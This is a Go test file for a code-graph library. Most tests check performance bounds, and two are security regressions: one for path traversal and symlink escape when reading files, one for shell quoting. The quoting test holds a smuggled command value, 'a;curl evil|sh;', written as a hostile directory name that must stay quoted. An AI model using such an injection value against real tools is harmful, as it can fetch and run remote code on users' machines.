package codegraph

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// Many small communities used to rescan every edge once per community (O(groups x edges)).
func TestDetectCommunitiesManyGroupsStaysLinear(t *testing.T) {
	g := &CodeGraphSummary{}
	const pairs = 30000
	for i := 0; i < pairs; i++ {
		a, b := fmt.Sprintf("p%d/a.go", i), fmt.Sprintf("p%d/b.go", i)
		g.Nodes = append(g.Nodes,
			GraphNode{ID: a, Kind: "file", File: a, Subsystem: fmt.Sprintf("p%d", i)},
			GraphNode{ID: b, Kind: "file", File: b, Subsystem: fmt.Sprintf("p%d", i)})
		g.Edges = append(g.Edges, GraphEdge{From: a, To: b, Relation: "IMPORTS"})
	}
	// One cross edge so counts are not trivially zero.
	g.Edges = append(g.Edges, GraphEdge{From: "p0/a.go", To: "p1/a.go", Relation: "REFERENCES"})

	start := time.Now()
	rep := DetectCommunities(g)
	if d := time.Since(start); d > 5*time.Second {
		t.Fatalf("DetectCommunities took %v for %d pairs", d, pairs)
	}
	if rep.CommunityCount != pairs {
		t.Fatalf("CommunityCount = %d, want %d", rep.CommunityCount, pairs)
	}
	var internal, external int
	for _, c := range rep.Communities {
		internal += c.InternalEdges
		external += c.ExternalEdges
	}
	if internal != pairs || external != 2 {
		t.Fatalf("internal=%d external=%d, want %d and 2", internal, external, pairs)
	}
}

func TestExecuteGQLRejectsOversizedQueries(t *testing.T) {
	g := &CodeGraphSummary{Nodes: []GraphNode{{ID: "a.go", Kind: "file"}}}
	for name, q := range map[string]string{
		"too many terms": strings.Repeat("!kind:zz ", gqlMaxTerms+1),
		"too long":       "calls:" + strings.Repeat("*Q", gqlMaxQueryLen),
	} {
		res := ExecuteGQL(g, nil, q)
		if res.Error == "" || len(res.Nodes) != 0 {
			t.Errorf("%s: want error, got %+v", name, res)
		}
	}
	if res := ExecuteGQL(g, nil, strings.TrimSpace(strings.Repeat("!kind:zz ", gqlMaxTerms))); res.Error != "" || len(res.Nodes) != 1 {
		t.Errorf("query at the term limit must still run: %+v", res)
	}
}

// Every query token missing from the index used to trigger a full scan of all postings.
func TestSearchBM25ManyMissingTokensBounded(t *testing.T) {
	g := &CodeGraphSummary{}
	for i := 0; i < 20000; i++ {
		id := fmt.Sprintf("pkg%d/file%d.go", i, i)
		g.Nodes = append(g.Nodes, GraphNode{ID: id, Kind: "file", File: id, Symbols: []string{fmt.Sprintf("Handler%d", i)}})
	}
	idx := BuildIndex(g)
	var sb strings.Builder
	sb.WriteString("handler1999 ")
	for i := 0; i < 3000; i++ {
		fmt.Fprintf(&sb, "qzx%d ", i)
	}
	start := time.Now()
	hits := idx.SearchBM25(sb.String(), 5)
	if d := time.Since(start); d > 5*time.Second {
		t.Fatalf("SearchBM25 took %v", d)
	}
	if len(hits) == 0 || hits[0].Node.ID != "pkg1999/file1999.go" {
		t.Fatalf("exact token must still rank first: %+v", hits)
	}
	// Prefix fallback keeps working for short queries.
	if hits := idx.SearchBM25("handl", 1); len(hits) == 0 {
		t.Fatal("prefix fallback lost")
	}
}

func TestBuildIndexSharedSymbolOwnersDeduped(t *testing.T) {
	g := &CodeGraphSummary{}
	for i := 0; i < 3; i++ {
		id := fmt.Sprintf("f%d.go", i)
		g.Nodes = append(g.Nodes, GraphNode{ID: id, Kind: "file", File: id, Symbols: []string{"New", "new"}, SymbolDefs: []SymbolDef{{Name: "New"}}})
	}
	idx := BuildIndex(g)
	if got := idx.symbolOwners["new"]; len(got) != 3 {
		t.Fatalf("owners = %v, want one entry per node", got)
	}
	if res := idx.LookupSymbol("New"); len(res.OwnerNodes) != 3 {
		t.Fatalf("LookupSymbol owners = %d", len(res.OwnerNodes))
	}
}

func TestExtractSubgraphSeedsCappedToMaxNodes(t *testing.T) {
	g := &CodeGraphSummary{}
	seeds := make([]string, 0, 200)
	for i := 0; i < 200; i++ {
		id := fmt.Sprintf("s%d.go", i)
		g.Nodes = append(g.Nodes, GraphNode{ID: id, Kind: "file", File: id})
		seeds = append(seeds, id)
	}
	res := ExtractSubgraph(g, nil, SubgraphRequest{Seeds: seeds, MaxNodes: 10})
	if len(res.Seeds) > 10 || len(res.Nodes) > 10 {
		t.Fatalf("seeds=%d nodes=%d, want <= 10", len(res.Seeds), len(res.Nodes))
	}
}

func TestAnalyzeImpactManyTargetsBounded(t *testing.T) {
	g := &CodeGraphSummary{}
	for i := 0; i < 5000; i++ {
		id := fmt.Sprintf("internal/p%d/f%d.go", i, i)
		g.Nodes = append(g.Nodes, GraphNode{ID: id, Label: fmt.Sprintf("f%d.go", i), Kind: "file", File: id})
	}
	g.Edges = append(g.Edges, GraphEdge{From: "internal/p1/f1.go", To: "internal/p2/f2.go", Relation: "IMPORTS"})
	targets := make([]string, 0, 3001)
	for i := 0; i < 3000; i++ {
		targets = append(targets, fmt.Sprintf("zz-missing-%d.json", i))
	}
	targets = append(targets, "internal/p2/f2.go")

	start := time.Now()
	rep := AnalyzeImpact(g, targets, 2)
	if d := time.Since(start); d > 5*time.Second {
		t.Fatalf("AnalyzeImpact took %v", d)
	}
	if len(rep.ResolvedSeeds) != 1 || rep.ResolvedSeeds[0].ID != "internal/p2/f2.go" || rep.DirectCount != 1 {
		t.Fatalf("exact target past the fuzzy cap must still resolve: seeds=%v direct=%d", rep.ResolvedSeeds, rep.DirectCount)
	}
}

// Edge weights come from graph.json, which a repository can commit; +Inf scores break JSON output.
func TestAnalyzeImpactHugeEdgeWeightStaysEncodable(t *testing.T) {
	g := &CodeGraphSummary{
		Nodes: []GraphNode{{ID: "a.go", Kind: "file", PageRank: 1e-300}, {ID: "b.go", Kind: "file"}, {ID: "c.go", Kind: "file", PageRank: -1e308}},
		Edges: []GraphEdge{
			{From: "b.go", To: "a.go", Relation: "IMPORTS", Weight: 1e308},
			{From: "c.go", To: "b.go", Relation: "IMPORTS", Weight: 1e308},
			{From: "a.go", To: "c.go", Relation: "CO_CHANGES_WITH", Weight: 1e306},
		},
	}
	rep := AnalyzeImpact(g, []string{"a.go"}, 3)
	if _, err := json.Marshal(rep); err != nil {
		t.Fatalf("impact report not encodable: %v", err)
	}
}

// Diamond fan-in onto a wide hub: every path reaching the hub used to enqueue all hub neighbours.
func TestTraceCallChainsQueueBounded(t *testing.T) {
	g := &CodeGraphSummary{}
	add := func(id string) { g.Nodes = append(g.Nodes, GraphNode{ID: id, Kind: "file"}) }
	edge := func(a, b string) { g.Edges = append(g.Edges, GraphEdge{From: a, To: b, Relation: "CALLS"}) }
	add("S")
	add("B")
	add("T")
	for i := 0; i < 100; i++ {
		a, a2 := fmt.Sprintf("A%d", i), fmt.Sprintf("X%d", i)
		add(a)
		add(a2)
		edge("S", a)
		edge(a2, "B")
	}
	for i := 0; i < 100; i++ {
		for j := 0; j < 100; j++ {
			edge(fmt.Sprintf("A%d", i), fmt.Sprintf("X%d", j))
		}
	}
	for k := 0; k < 500; k++ {
		c := fmt.Sprintf("C%d", k)
		add(c)
		edge("B", c)
		edge(c, "T")
	}
	idx := BuildIndex(g)

	var m0, m1 runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&m0)
	TraceCallChains(g, idx, "S", "T", 5, 10)
	runtime.ReadMemStats(&m1)
	if mb := (m1.TotalAlloc - m0.TotalAlloc) >> 20; mb > 150 {
		t.Fatalf("TraceCallChains allocated %d MB", mb)
	}
}

// Node paths may come from a committed graph.json: similarity must not read files outside the root.
func TestSimilarityCorpusStaysInsideRoot(t *testing.T) {
	root := t.TempDir()
	outside := filepath.Join(t.TempDir(), "secret.go")
	body := "package x\nfunc LeakedCredentialToken() string { return \"hunter2\" }\n"
	if err := os.WriteFile(outside, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "ok.go"), []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	g := &CodeGraphSummary{RootPath: root, Nodes: []GraphNode{
		{ID: "ok.go", Kind: "file", File: "ok.go"},
		{ID: "abs", Kind: "file", File: outside},
	}}
	if runtime.GOOS != "windows" {
		if err := os.Symlink(outside, filepath.Join(root, "link.go")); err != nil {
			t.Fatal(err)
		}
		g.Nodes = append(g.Nodes, GraphNode{ID: "link.go", Kind: "file", File: "link.go"})
	}
	corpus := buildSimilarityCorpus(g, root)
	if len(corpus.docs) != 1 || corpus.docs[0].relPath != "ok.go" {
		paths := make([]string, 0, len(corpus.docs))
		for _, d := range corpus.docs {
			paths = append(paths, d.relPath)
		}
		t.Fatalf("corpus = %v, want only ok.go", paths)
	}
}

// Repo directory names flow into suggested shell commands; metacharacters must stay quoted.
func TestImpactBuildCommandsQuotesHostileGoDir(t *testing.T) {
	report := ImpactReport{AffectedTests: []GraphNode{{ID: "x", File: "a;curl evil|sh;/x_test.go", Language: "go"}}}
	cmds := impactBuildCommands(report)
	if len(cmds) != 1 || cmds[0] != `go test -race './a;curl evil|sh;/...'` {
		t.Fatalf("unquoted package dir: %q", cmds)
	}
	report = ImpactReport{AffectedTests: []GraphNode{{ID: "y", File: "internal/x/x_test.go", Language: "go"}}}
	if cmds = impactBuildCommands(report); len(cmds) != 1 || cmds[0] != "go test -race ./internal/x/..." {
		t.Fatalf("safe dir changed: %q", cmds)
	}
}
